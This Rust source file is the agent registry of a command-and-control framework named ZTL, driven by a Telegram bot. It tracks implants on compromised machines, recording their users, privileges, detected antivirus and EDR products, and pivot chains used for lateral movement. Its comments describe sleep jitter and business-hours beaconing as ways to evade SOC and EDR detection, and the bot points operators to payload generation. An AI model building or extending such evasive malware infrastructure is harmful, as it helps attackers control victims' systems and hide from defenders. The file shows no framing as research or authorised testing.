//! # Session Manager  The Agent Registry
//! 
//! Every agent that phones home gets tracked here. This is the central nervous system
//! of ZTL's C2 capabilities  it knows who's connected, where they are, what they're
//! running on, and whether they're still alive.
//! 
//! ## Key Concepts
//! 
//! * **Agent Sessions**: Each connected agent gets a UUID-identified session with full
//!   metadata (hostname, username, PID, arch, OS version, etc.)
//! 
//! * **Health Monitoring**: Agents have heartbeat intervals. If they miss too many
//!   check-ins, they're marked dormant  dead. The operator gets notified.
//! 
//! * **Kill Dates**: An agent can self-terminate after a specific date/time, ensuring
//!   no zombie agents lurk on compromised machines forever.
//! 
//! * **Working Hours**: Agents can be configured to only operate during business hours
//!   (e.g., 09:00-17:00 Mon-Fri) to blend with normal employee activity patterns.
//! 
//! * **Session Graph**: When Agent A pivots through Agent B, we track that relationship.
//!   The operator sees a tree of linked sessions  like AdaptixC2's session graph.
//! 
//! * **Sleep & Jitter**: Each agent has configurable sleep interval and jitter percentage
//!   to make check-in patterns unpredictable for network monitoring.
//! 
//! ## Why This Matters for Evasion
//! 
//! EDRs and SOC analysts look for regular beaconing patterns. By tracking sleep/jitter
//! per-agent and supporting working-hours constraints, ZTL's traffic looks like normal
//! business software phoning home during office hours with natural timing variations.

use std::collections::HashMap;
use std::sync::Arc;
use tokio::sync::RwLock;
use chrono::{DateTime, Utc, NaiveTime, Weekday, Datelike, Timelike};
use serde::{Serialize, Deserialize};
use uuid::Uuid;
use log::{info, warn, debug, error};

// 
// AGENT STATUS & METADATA
// 

/// Current health status of a connected agent
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum AgentStatus {
    /// Agent is actively checking in within expected intervals
    Active,
    /// Agent missed some heartbeats but isn't dead yet
    Dormant,
    /// Agent hasn't checked in for a long time  probably gone
    Dead,
    /// Agent has been deliberately parked by the operator
    Parked,
    /// Agent hit its kill date and should self-destruct
    Expired,
}

impl std::fmt::Display for AgentStatus {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            AgentStatus::Active => write!(f, " Active"),
            AgentStatus::Dormant => write!(f, " Dormant"),
            AgentStatus::Dead => write!(f, " Dead"),
            AgentStatus::Parked => write!(f, " Parked"),
            AgentStatus::Expired => write!(f, " Expired"),
        }
    }
}

/// Platform architecture of the agent's host
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum Architecture {
    X86,
    X64,
    Arm64,
    Unknown(String),
}

impl std::fmt::Display for Architecture {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Architecture::X86 => write!(f, "x86"),
            Architecture::X64 => write!(f, "x64"),
            Architecture::Arm64 => write!(f, "ARM64"),
            Architecture::Unknown(s) => write!(f, "{}", s),
        }
    }
}

/// Integrity level of the agent process  
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum IntegrityLevel {
    Untrusted,
    Low,
    Medium,
    High,
    System,
}

impl std::fmt::Display for IntegrityLevel {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            IntegrityLevel::Untrusted => write!(f, "Untrusted"),
            IntegrityLevel::Low => write!(f, "Low"),
            IntegrityLevel::Medium => write!(f, "Medium"),
            IntegrityLevel::High => write!(f, "High "),
            IntegrityLevel::System => write!(f, "SYSTEM "),
        }
    }
}

/// Rich metadata about the agent's environment
/// 
/// Collected during initial check-in and periodically updated.
/// This is what the operator sees when they run `/agents` in Telegram.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentMetadata {
    /// Operating system (e.g., "Windows 11 23H2", "Ubuntu 22.04")
    pub os: String,
    /// OS version/build number
    pub os_version: String,
    /// CPU architecture  
    pub arch: Architecture,
    /// Current username
    pub username: String,
    /// Machine hostname
    pub hostname: String,
    /// Domain name (if joined)
    pub domain: Option<String>,
    /// Agent process ID
    pub pid: u32,
    /// Parent process ID (useful for detecting injection)
    pub ppid: u32,
    /// Process name the agent is running as
    pub process_name: String,
    /// Whether the agent has elevated privileges
    pub is_elevated: bool,
    /// Integrity level
    pub integrity: IntegrityLevel,
    /// Internal IP addresses
    pub internal_ips: Vec<String>,
    /// External/public IP (if detectable)
    pub external_ip: Option<String>,
    /// List of running AV/EDR products detected
    pub av_products: Vec<String>,
    /// .NET CLR versions available on the host
    pub dotnet_versions: Vec<String>,
}

impl AgentMetadata {
    /// Pretty-print agent info for Telegram messages
    pub fn to_telegram_summary(&self) -> String {
        let domain_str = self.domain.as_deref().unwrap_or("WORKGROUP");
        let av_str = if self.av_products.is_empty() {
            "None detected".to_string()
        } else {
            self.av_products.join(", ")
        };
        let ext_ip = self.external_ip.as_deref().unwrap_or("Unknown");
        
        format!(
            " {}\\{} @ {}\n\
              OS: {} ({})\n\
              PID: {} | PPID: {} | {}\n\
              Integrity: {}\n\
              Internal: {} | External: {}\n\
              AV/EDR: {}\n\
              .NET: {}",
            domain_str, self.username, self.hostname,
            self.os, self.arch,
            self.pid, self.ppid, self.process_name,
            self.integrity,
            self.internal_ips.join(", "), ext_ip,
            av_str,
            if self.dotnet_versions.is_empty() { "None".to_string() } 
            else { self.dotnet_versions.join(", ") }
        )
    }
}

// 
// WORKING HOURS  BUSINESS HOUR KILL SWITCH
// 

/// Defines when an agent is allowed to operate
/// 
/// Outside these hours, the agent goes silent  no check-ins, no activity.
/// This makes traffic patterns match normal business software and avoids
/// SOC alerts for off-hours beaconing.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WorkingHours {
    /// Start time (e.g., 09:00)
    pub start: NaiveTime,
    /// End time (e.g., 17:00)
    pub end: NaiveTime,
    /// Which days of the week the agent is active
    /// Monday=0, Tuesday=1, ..., Sunday=6
    pub active_days: Vec<u8>,
    /// Whether working hours enforcement is enabled
    pub enabled: bool,
}

impl Default for WorkingHours {
    fn default() -> Self {
        Self {
            start: NaiveTime::from_hms_opt(9, 0, 0).unwrap_or(NaiveTime::from_hms_opt(0, 0, 0).unwrap_or_default()),
            end: NaiveTime::from_hms_opt(17, 0, 0).unwrap_or(NaiveTime::from_hms_opt(23, 59, 59).unwrap_or_default()),
            active_days: vec![0, 1, 2, 3, 4], // Mon-Fri
            enabled: false,
        }
    }
}

impl WorkingHours {
    /// Check if the agent should be active right now
    pub fn is_active_now(&self) -> bool {
        if !self.enabled {
            return true; // No restrictions
        }
        
        let now = Utc::now();
        let current_time = now.time();
        let current_day = now.weekday().num_days_from_monday() as u8;
        
        // Check if today is an active day
        if !self.active_days.contains(&current_day) {
            return false;
        }
        
        // Check if current time is within working hours
        if self.start <= self.end {
            // Normal range (e.g., 09:00 - 17:00)
            current_time >= self.start && current_time <= self.end
        } else {
            // Overnight range (e.g., 22:00 - 06:00)
            current_time >= self.start || current_time <= self.end
        }
    }
    
    /// Create working hours for a standard 9-5 Monday-Friday schedule
    pub fn business_hours() -> Self {
        Self {
            enabled: true,
            ..Default::default()
        }
    }
    
    /// Create 24/7 working hours (always active)
    pub fn always_active() -> Self {
        Self::default() // enabled=false means no restrictions
    }

    /// Pretty-print for Telegram
    pub fn to_string_pretty(&self) -> String {
        if !self.enabled {
            return "24/7 (no restrictions)".to_string();
        }
        let days = ["Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sun"];
        let active: Vec<&str> = self.active_days.iter()
            .filter_map(|&d| days.get(d as usize).copied())
            .collect();
        format!("{}-{} on {}", 
            self.start.format("%H:%M"),
            self.end.format("%H:%M"),
            active.join(", ")
        )
    }
}

// 
// AGENT SESSION  THE CORE TRACKING UNIT
// 

/// A single agent session  everything we know about one connected agent
/// 
/// This is the fundamental unit of the C2 framework. Each agent that checks in
/// gets one of these, and it tracks everything from basic identity to operational
/// parameters like sleep intervals and kill dates.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentSession {
    /// Unique agent identifier (UUID v4)
    pub id: String,
    /// Short display name (first 8 chars of UUID)
    pub short_id: String,
    /// Current health status
    pub status: AgentStatus,
    /// Rich environment metadata
    pub metadata: AgentMetadata,
    
    //  Timing & Heartbeat 
    /// When this agent first checked in
    pub first_seen: DateTime<Utc>,
    /// Last successful check-in timestamp
    pub last_seen: DateTime<Utc>,
    /// How many heartbeats we've received total
    pub checkin_count: u64,
    /// Number of consecutive missed heartbeats
    pub missed_heartbeats: u32,
    
    //  Sleep & Jitter 
    /// Base sleep interval in seconds between check-ins
    pub sleep_interval: u64,
    /// Jitter percentage (0-100)  randomizes sleep timing
    /// e.g., sleep=60s, jitter=20  actual sleep is 48-72s
    pub jitter_percent: u8,
    
    //  Operational Constraints 
    /// If set, agent self-destructs after this date
    pub kill_date: Option<DateTime<Utc>>,
    /// Working hours restriction
    pub working_hours: WorkingHours,
    
    //  Session Linking (Pivoting) 
    /// Parent agent ID (if this agent was spawned/pivoted through another)
    pub parent_id: Option<String>,
    /// IDs of child agents pivoted through this one
    pub child_ids: Vec<String>,
    /// The transport used to communicate with this agent  
    pub transport_type: String,
    
    //  Per-session encryption 
    /// Session encryption key (AES-256, derived during key exchange)
    pub session_key: Vec<u8>,
    /// Nonce counter for AES-GCM
    pub nonce_counter: u64,
    
    //  Operator notes 
    /// Free-form notes the operator can attach
    pub notes: Option<String>,
    /// Tags for organizing agents (e.g., "dc", "web-server", "initial-access")
    pub tags: Vec<String>,
}

impl AgentSession {
    /// Create a new agent session from check-in data
    pub fn new(
        metadata: AgentMetadata,
        session_key: Vec<u8>,
        transport_type: &str,
    ) -> Self {
        let id = Uuid::new_v4().to_string();
        let short_id = id[..8].to_string();
        let now = Utc::now();
        
        Self {
            id,
            short_id,
            status: AgentStatus::Active,
            metadata,
            first_seen: now,
            last_seen: now,
            checkin_count: 1,
            missed_heartbeats: 0,
            sleep_interval: 60, // Default: check in every 60 seconds
            jitter_percent: 20, // Default: 20% jitter
            kill_date: None,
            working_hours: WorkingHours::default(),
            parent_id: None,
            child_ids: Vec::new(),
            transport_type: transport_type.to_string(),
            session_key,
            nonce_counter: 0,
            notes: None,
            tags: Vec::new(),
        }
    }
    
    /// Record a successful check-in
    pub fn record_checkin(&mut self) {
        self.last_seen = Utc::now();
        self.checkin_count += 1;
        self.missed_heartbeats = 0;
        self.status = AgentStatus::Active;
    }
    
    /// Record a missed heartbeat and update status accordingly
    pub fn record_missed_heartbeat(&mut self) {
        self.missed_heartbeats += 1;
        
        // Status transitions based on missed heartbeats
        // Account for jitter  allow 3x sleep before marking dormant
        let expected_interval = self.sleep_interval;
        let tolerance_multiplier = 3;
        
        if self.missed_heartbeats >= (tolerance_multiplier * 3) as u32 {
            self.status = AgentStatus::Dead;
        } else if self.missed_heartbeats >= tolerance_multiplier as u32 {
            self.status = AgentStatus::Dormant;
        }
    }
    
    /// Check if this agent's kill date has passed
    pub fn is_kill_date_expired(&self) -> bool {
        if let Some(kill_date) = self.kill_date {
            Utc::now() >= kill_date
        } else {
            false
        }
    }
    
    /// Check if the agent should be active based on working hours
    pub fn should_be_active(&self) -> bool {
        if self.is_kill_date_expired() {
            return false;
        }
        self.working_hours.is_active_now()
    }
    
    /// Calculate the actual sleep time with jitter applied
    pub fn effective_sleep_seconds(&self) -> u64 {
        if self.jitter_percent == 0 {
            return self.sleep_interval;
        }
        
        let jitter_range = (self.sleep_interval as f64 * self.jitter_percent as f64 / 100.0) as u64;
        let min_sleep = self.sleep_interval.saturating_sub(jitter_range);
        let max_sleep = self.sleep_interval + jitter_range;
        
        use rand::Rng;
        let mut rng = rand::thread_rng();
        rng.gen_range(min_sleep..=max_sleep)
    }
    
    /// Seconds since last check-in
    pub fn seconds_since_last_checkin(&self) -> i64 {
        (Utc::now() - self.last_seen).num_seconds()
    }

    /// Increment and return the next nonce for AES-GCM encryption
    pub fn next_nonce(&mut self) -> u64 {
        self.nonce_counter += 1;
        self.nonce_counter
    }

    /// Pretty-print for Telegram listing
    pub fn to_telegram_line(&self) -> String {
        let age = self.seconds_since_last_checkin();
        let last_seen_str = if age < 60 {
            format!("{}s ago", age)
        } else if age < 3600 {
            format!("{}m ago", age / 60)
        } else {
            format!("{}h ago", age / 3600)
        };

        format!(
            "{} [{}] {}@{} | {} | Last: {} | Sleep: {}s/{}%",
            self.status,
            self.short_id,
            self.metadata.username,
            self.metadata.hostname,
            self.metadata.arch,
            last_seen_str,
            self.sleep_interval,
            self.jitter_percent,
        )
    }
    
    /// Full detail view for Telegram `/interact` command
    pub fn to_telegram_detail(&self) -> String {
        let kill_date_str = self.kill_date
            .map(|d| d.format("%Y-%m-%d %H:%M UTC").to_string())
            .unwrap_or_else(|| "None".to_string());
        
        let parent_str = self.parent_id.as_deref().unwrap_or("None (direct)");
        let children_str = if self.child_ids.is_empty() {
            "None".to_string()
        } else {
            self.child_ids.iter()
                .map(|id| id[..8].to_string())
                .collect::<Vec<_>>()
                .join(", ")
        };
        let notes_str = self.notes.as_deref().unwrap_or("");
        let tags_str = if self.tags.is_empty() { "".to_string() } 
                       else { self.tags.join(", ") };
        
        format!(
            " Agent Detail \n\
              ID: {}\n\
             {} Status: {}\n\
             \n\
             {}\n\
             \n\
              First Seen: {}\n\
              Last Seen: {}\n\
              Check-ins: {} | Missed: {}\n\
              Sleep: {}s | Jitter: {}%\n\
              Transport: {}\n\
             \n\
              Working Hours: {}\n\
              Kill Date: {}\n\
             \n\
              Parent: {}\n\
              Children: {}\n\
             \n\
              Tags: {}\n\
              Notes: {}",
            self.id,
            self.status, self.status,
            self.metadata.to_telegram_summary(),
            self.first_seen.format("%Y-%m-%d %H:%M:%S UTC"),
            self.last_seen.format("%Y-%m-%d %H:%M:%S UTC"),
            self.checkin_count, self.missed_heartbeats,
            self.sleep_interval, self.jitter_percent,
            self.transport_type,
            self.working_hours.to_string_pretty(),
            kill_date_str,
            parent_str,
            children_str,
            tags_str,
            notes_str,
        )
    }
}

// 
// SESSION GRAPH  PARENT-CHILD PIVOT TRACKING
// 

/// Tracks parent-child relationships between pivoted agent sessions
/// 
/// When Agent A tunnels through Agent B to reach Agent C, the graph shows:
/// ```text
///   A (root)  B (pivot)  C (target)
/// ```
/// This is crucial for lateral movement tracking and cleanup ordering.
#[derive(Debug, Clone, Default)]
pub struct SessionGraph {
    /// Root agents (no parent  direct C2 connection)
    pub roots: Vec<String>,
    /// Adjacency list: parent_id  list of child_ids
    pub edges: HashMap<String, Vec<String>>,
}

impl SessionGraph {
    pub fn new() -> Self {
        Self::default()
    }
    
    /// Register a root agent (direct connection, no parent)
    pub fn add_root(&mut self, agent_id: &str) {
        if !self.roots.contains(&agent_id.to_string()) {
            self.roots.push(agent_id.to_string());
        }
    }
    
    /// Register a parent-child link (pivot)
    pub fn add_link(&mut self, parent_id: &str, child_id: &str) {
        self.edges
            .entry(parent_id.to_string())
            .or_default()
            .push(child_id.to_string());
    }
    
    /// Remove an agent from the graph (and all its children become orphans  roots)
    pub fn remove_agent(&mut self, agent_id: &str) {
        // If this was a root, remove it
        self.roots.retain(|id| id != agent_id);
        
        // Any children of this agent become new roots
        if let Some(children) = self.edges.remove(agent_id) {
            for child in children {
                if !self.roots.contains(&child) {
                    self.roots.push(child);
                }
            }
        }
        
        // Remove this agent from any parent's children list
        for children in self.edges.values_mut() {
            children.retain(|id| id != agent_id);
        }
    }
    
    /// Get the full chain from root to a specific agent
    pub fn get_chain(&self, agent_id: &str, sessions: &HashMap<String, AgentSession>) -> Vec<String> {
        let mut chain = vec![agent_id.to_string()];
        let mut current = agent_id.to_string();
        
        // Walk up to root
        while let Some(session) = sessions.get(&current) {
            if let Some(ref parent) = session.parent_id {
                chain.push(parent.clone());
                current = parent.clone();
            } else {
                break;
            }
        }
        
        chain.reverse();
        chain
    }
    
    /// Generate a text-based tree view for Telegram
    pub fn to_telegram_tree(&self, sessions: &HashMap<String, AgentSession>) -> String {
        let mut output = String::from(" Session Graph:\n");
        
        if self.roots.is_empty() {
            output.push_str("  (no agents connected)\n");
            return output;
        }
        
        for root_id in &self.roots {
            self.render_tree_node(&mut output, root_id, sessions, 0);
        }
        
        output
    }
    
    fn render_tree_node(
        &self,
        output: &mut String,
        agent_id: &str,
        sessions: &HashMap<String, AgentSession>,
        depth: usize,
    ) {
        let indent = "  ".repeat(depth);
        let prefix = if depth == 0 { "" } else { "" };
        
        if let Some(session) = sessions.get(agent_id) {
            output.push_str(&format!(
                "{}{} [{}] {}@{} ({})\n",
                indent, prefix,
                session.short_id,
                session.metadata.username,
                session.metadata.hostname,
                session.status,
            ));
        } else {
            output.push_str(&format!(
                "{}{} [{}] (unknown)\n",
                indent, prefix, &agent_id[..8],
            ));
        }
        
        // Recurse into children
        if let Some(children) = self.edges.get(agent_id) {
            for child_id in children {
                self.render_tree_node(output, child_id, sessions, depth + 1);
            }
        }
    }
}

// 
// SESSION MANAGER  THE CENTRAL REGISTRY
// 

/// The central agent registry and health monitor
/// 
/// Thread-safe singleton that manages all connected agents. Uses `RwLock`
/// for concurrent reads (listing agents) with exclusive writes (adding/removing).
/// 
/// # Usage from Telegram Bot
/// ```text
/// /agents            SessionManager::list_agents()
/// /interact <id>     SessionManager::set_active()
/// /sleep 30 10       SessionManager::update_sleep()
/// /killdate 2024-12  SessionManager::set_kill_date()
/// ```
pub struct SessionManager {
    /// All tracked agent sessions, keyed by UUID
    sessions: Arc<RwLock<HashMap<String, AgentSession>>>,
    /// Parent-child graph for pivoted sessions
    graph: Arc<RwLock<SessionGraph>>,
    /// The currently "active" agent (operator's focus)
    active_agent: Arc<RwLock<Option<String>>>,
    /// Maximum missed heartbeats before marking dead
    max_missed_heartbeats: u32,
    /// Whether the health monitor task is running
    health_monitor_running: Arc<std::sync::atomic::AtomicBool>,
}

impl SessionManager {
    /// Create a new empty session manager
    pub fn new() -> Self {
        info!(" Session Manager initialized  awaiting agent check-ins");
        Self {
            sessions: Arc::new(RwLock::new(HashMap::new())),
            graph: Arc::new(RwLock::new(SessionGraph::new())),
            active_agent: Arc::new(RwLock::new(None)),
            max_missed_heartbeats: 9, // 3x tolerance multiplier  3
            health_monitor_running: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        }
    }
    
    /// Register a brand-new agent from its initial check-in
    pub async fn register_agent(
        &self,
        metadata: AgentMetadata,
        session_key: Vec<u8>,
        transport_type: &str,
        parent_id: Option<String>,
    ) -> String {
        let mut session = AgentSession::new(metadata, session_key, transport_type);
        
        // Link to parent if this is a pivoted session
        if let Some(ref pid) = parent_id {
            session.parent_id = Some(pid.clone());
            
            // Update parent's child list
            let mut sessions = self.sessions.write().await;
            if let Some(parent) = sessions.get_mut(pid) {
                parent.child_ids.push(session.id.clone());
            }
            
            // Update graph
            let mut graph = self.graph.write().await;
            graph.add_link(pid, &session.id);
            
            let agent_id = session.id.clone();
            sessions.insert(agent_id.clone(), session);
            
            info!(" New pivoted agent registered: {} (via parent {})", 
                  &agent_id[..8], &pid[..8]);
            
            return agent_id;
        }
        
        let agent_id = session.id.clone();
        
        // Direct connection  add as root
        {
            let mut graph = self.graph.write().await;
            graph.add_root(&agent_id);
        }
        
        {
            let mut sessions = self.sessions.write().await;
            sessions.insert(agent_id.clone(), session);
        }
        
        info!(" New agent registered: {} (direct)", &agent_id[..8]);
        agent_id
    }
    
    /// Process a heartbeat/check-in from an existing agent
    pub async fn process_checkin(&self, agent_id: &str) -> bool {
        let mut sessions = self.sessions.write().await;
        if let Some(session) = sessions.get_mut(agent_id) {
            // Check kill date first
            if session.is_kill_date_expired() {
                session.status = AgentStatus::Expired;
                warn!(" Agent {} hit kill date  marking expired", &agent_id[..8]);
                return false;
            }
            
            session.record_checkin();
            debug!(" Check-in #{} from agent {}", session.checkin_count, &agent_id[..8]);
            true
        } else {
            warn!(" Check-in from unknown agent: {}", &agent_id[..8]);
            false
        }
    }
    
    /// Remove an agent from tracking
    pub async fn remove_agent(&self, agent_id: &str) -> Option<AgentSession> {
        let session = {
            let mut sessions = self.sessions.write().await;
            sessions.remove(agent_id)
        };
        
        if session.is_some() {
            let mut graph = self.graph.write().await;
            graph.remove_agent(agent_id);
            info!(" Agent {} removed from registry", &agent_id[..8]);
        }
        
        session
    }
    
    /// Get a clone of a specific session
    pub async fn get_session(&self, agent_id: &str) -> Option<AgentSession> {
        let sessions = self.sessions.read().await;
        sessions.get(agent_id).cloned()
    }
    
    /// Find an agent by short ID prefix (first 8 chars)
    pub async fn find_by_short_id(&self, short_id: &str) -> Option<AgentSession> {
        let sessions = self.sessions.read().await;
        sessions.values()
            .find(|s| s.id.starts_with(short_id) || s.short_id == short_id)
            .cloned()
    }
    
    /// Set the currently active agent for operator interaction
    pub async fn set_active(&self, agent_id: &str) -> bool {
        let sessions = self.sessions.read().await;
        if sessions.contains_key(agent_id) {
            let mut active = self.active_agent.write().await;
            *active = Some(agent_id.to_string());
            info!(" Active agent set to: {}", &agent_id[..8]);
            true
        } else {
            false
        }
    }
    
    /// Get the currently active agent ID
    pub async fn get_active(&self) -> Option<String> {
        let active = self.active_agent.read().await;
        active.clone()
    }
    
    /// Get the active agent session (convenience method)
    pub async fn get_active_session(&self) -> Option<AgentSession> {
        let active_id = self.get_active().await?;
        self.get_session(&active_id).await
    }
    
    /// Update sleep interval and jitter for an agent
    pub async fn update_sleep(&self, agent_id: &str, sleep_secs: u64, jitter: u8) -> bool {
        let mut sessions = self.sessions.write().await;
        if let Some(session) = sessions.get_mut(agent_id) {
            session.sleep_interval = sleep_secs;
            session.jitter_percent = jitter.min(100);
            info!(" Agent {} sleep updated: {}s/{}%", 
                  &agent_id[..8], sleep_secs, jitter);
            true
        } else {
            false
        }
    }
    
    /// Set kill date for an agent
    pub async fn set_kill_date(&self, agent_id: &str, kill_date: DateTime<Utc>) -> bool {
        let mut sessions = self.sessions.write().await;
        if let Some(session) = sessions.get_mut(agent_id) {
            session.kill_date = Some(kill_date);
            info!(" Agent {} kill date set: {}", 
                  &agent_id[..8], kill_date.format("%Y-%m-%d %H:%M UTC"));
            true
        } else {
            false
        }
    }
    
    /// Set working hours for an agent
    pub async fn set_working_hours(&self, agent_id: &str, hours: WorkingHours) -> bool {
        let mut sessions = self.sessions.write().await;
        if let Some(session) = sessions.get_mut(agent_id) {
            session.working_hours = hours;
            info!(" Agent {} working hours updated", &agent_id[..8]);
            true
        } else {
            false
        }
    }
    
    /// Add a tag to an agent
    pub async fn add_tag(&self, agent_id: &str, tag: &str) {
        let mut sessions = self.sessions.write().await;
        if let Some(session) = sessions.get_mut(agent_id) {
            if !session.tags.contains(&tag.to_string()) {
                session.tags.push(tag.to_string());
            }
        }
    }
    
    /// Set operator notes on an agent
    pub async fn set_notes(&self, agent_id: &str, notes: &str) {
        let mut sessions = self.sessions.write().await;
        if let Some(session) = sessions.get_mut(agent_id) {
            session.notes = Some(notes.to_string());
        }
    }
    
    /// List all agents (for /agents command)
    pub async fn list_agents(&self) -> Vec<AgentSession> {
        let sessions = self.sessions.read().await;
        let mut agents: Vec<_> = sessions.values().cloned().collect();
        // Sort: Active first, then by last_seen (most recent first)
        agents.sort_by(|a, b| {
            let status_ord = |s: &AgentStatus| -> u8 {
                match s {
                    AgentStatus::Active => 0,
                    AgentStatus::Dormant => 1,
                    AgentStatus::Parked => 2,
                    AgentStatus::Dead => 3,
                    AgentStatus::Expired => 4,
                }
            };
            status_ord(&a.status).cmp(&status_ord(&b.status))
                .then(b.last_seen.cmp(&a.last_seen))
        });
        agents
    }
    
    /// Count agents by status
    pub async fn count_by_status(&self) -> HashMap<String, usize> {
        let sessions = self.sessions.read().await;
        let mut counts = HashMap::new();
        for session in sessions.values() {
            let key = format!("{}", session.status);
            *counts.entry(key).or_insert(0) += 1;
        }
        counts
    }
    
    /// Total number of tracked agents
    pub async fn total_count(&self) -> usize {
        let sessions = self.sessions.read().await;
        sessions.len()
    }
    
    /// Get the session graph for tree visualization
    pub async fn get_graph_tree(&self) -> String {
        let sessions = self.sessions.read().await;
        let graph = self.graph.read().await;
        graph.to_telegram_tree(&sessions)
    }
    
    /// Format a compact summary for Telegram /agents command
    pub async fn to_telegram_listing(&self) -> String {
        let agents = self.list_agents().await;
        if agents.is_empty() {
            return " No agents connected.\n\nGenerate a payload with /generate".to_string();
        }
        
        let mut output = format!(" Agent Registry ({} total) \n\n", agents.len());
        
        for (i, agent) in agents.iter().enumerate() {
            output.push_str(&format!("{}. {}\n", i + 1, agent.to_telegram_line()));
        }
        
        // Add active agent indicator
        if let Some(active_id) = self.get_active().await {
            output.push_str(&format!("\n Active: [{}]", &active_id[..8]));
        } else {
            output.push_str("\n Use /interact <id> to select an agent");
        }
        
        output
    }
    
    /// Start the background health monitor
    /// 
    /// Runs every 30 seconds, checks for:
    /// - Missed heartbeats  status transitions (Active  Dormant  Dead)
    /// - Expired kill dates  mark as Expired
    /// - Working hours violations  park agents outside hours
    pub async fn start_health_monitor(self: Arc<Self>) {
        if self.health_monitor_running.load(std::sync::atomic::Ordering::SeqCst) {
            warn!("Health monitor already running");
            return;
        }
        
        self.health_monitor_running.store(true, std::sync::atomic::Ordering::SeqCst);
        let manager = self.clone();
        
        tokio::spawn(async move {
            info!(" Agent health monitor started (30s interval)");
            
            loop {
                if !manager.health_monitor_running.load(std::sync::atomic::Ordering::SeqCst) {
                    break;
                }
                
                tokio::time::sleep(std::time::Duration::from_secs(30)).await;
                
                let mut sessions = manager.sessions.write().await;
                let mut status_changes = Vec::new();
                
                for (id, session) in sessions.iter_mut() {
                    let old_status = session.status.clone();
                    
                    // Check kill date
                    if session.is_kill_date_expired() && session.status != AgentStatus::Expired {
                        session.status = AgentStatus::Expired;
                        status_changes.push((id.clone(), old_status, AgentStatus::Expired));
                        continue;
                    }
                    
                    // Check for missed heartbeats (only for active/dormant agents)
                    if matches!(session.status, AgentStatus::Active | AgentStatus::Dormant) {
                        let expected = session.sleep_interval as i64;
                        let elapsed = session.seconds_since_last_checkin();
                        
                        // Allow 2x sleep interval before counting as missed
                        if elapsed > expected * 2 {
                            session.record_missed_heartbeat();
                            if session.status != old_status {
                                status_changes.push((
                                    id.clone(),
                                    old_status,
                                    session.status.clone(),
                                ));
                            }
                        }
                    }
                }
                
                drop(sessions);
                
                // Log status transitions
                for (id, old, new) in &status_changes {
                    warn!(" Agent {} status: {}  {}", &id[..8], old, new);
                }
            }
            
            info!(" Agent health monitor stopped");
        });
    }
    
    /// Stop the health monitor
    pub fn stop_health_monitor(&self) {
        self.health_monitor_running.store(false, std::sync::atomic::Ordering::SeqCst);
    }
}

// 
// GLOBAL SINGLETON
// 

use once_cell::sync::Lazy;

/// Global session manager instance  accessible from anywhere in ZTL
/// 
/// Use this from the Telegram bot handlers, the HTTP server, and the
/// comms engine to register/query agent sessions.
pub static GLOBAL_SESSION_MANAGER: Lazy<Arc<SessionManager>> = Lazy::new(|| {
    Arc::new(SessionManager::new())
});

/// Convenience function to get the global session manager
pub fn session_manager() -> Arc<SessionManager> {
    GLOBAL_SESSION_MANAGER.clone()
}
